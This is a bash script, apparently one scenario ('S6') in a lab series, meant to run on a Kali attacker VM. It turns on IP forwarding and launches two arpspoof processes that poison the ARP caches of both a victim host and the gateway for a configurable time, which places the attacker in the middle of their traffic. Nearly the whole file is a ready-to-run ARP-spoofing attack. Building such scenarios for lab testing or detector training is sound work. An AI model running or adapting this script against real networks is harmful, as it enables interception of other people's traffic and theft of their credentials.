#!/bin/bash
# S6 — arpspoof bidirectional: poisons both Victim AND Gateway
# Run on VM-Attacker (Kali Linux)
# Usage: bash vm_attacker_s6.sh [duration_seconds]

IFACE="eth0"
VICTIM="192.168.3.100"
GATEWAY="192.168.3.1"
DURATION="${1:-600}"

echo "S6 — arpspoof bidirectional"
echo "  Poisoning Victim ($VICTIM) + Gateway ($GATEWAY)"
echo "  Duration : ${DURATION}s"
echo ""

echo 1 | sudo tee /proc/sys/net/ipv4/ip_forward > /dev/null

# Run two arpspoof instances in parallel
sudo arpspoof -i "$IFACE" -t "$VICTIM"  "$GATEWAY" &
PID1=$!
sudo arpspoof -i "$IFACE" -t "$GATEWAY" "$VICTIM"  &
PID2=$!

cleanup() {
    echo ""
    echo "Stopping arpspoof (PID $PID1, $PID2)..."
    kill "$PID1" "$PID2" 2>/dev/null
    wait "$PID1" "$PID2" 2>/dev/null
    echo "S6 done."
}
trap cleanup INT TERM

echo "Both directions running (PID $PID1, $PID2). Stopping in ${DURATION}s..."
sleep "$DURATION"

cleanup
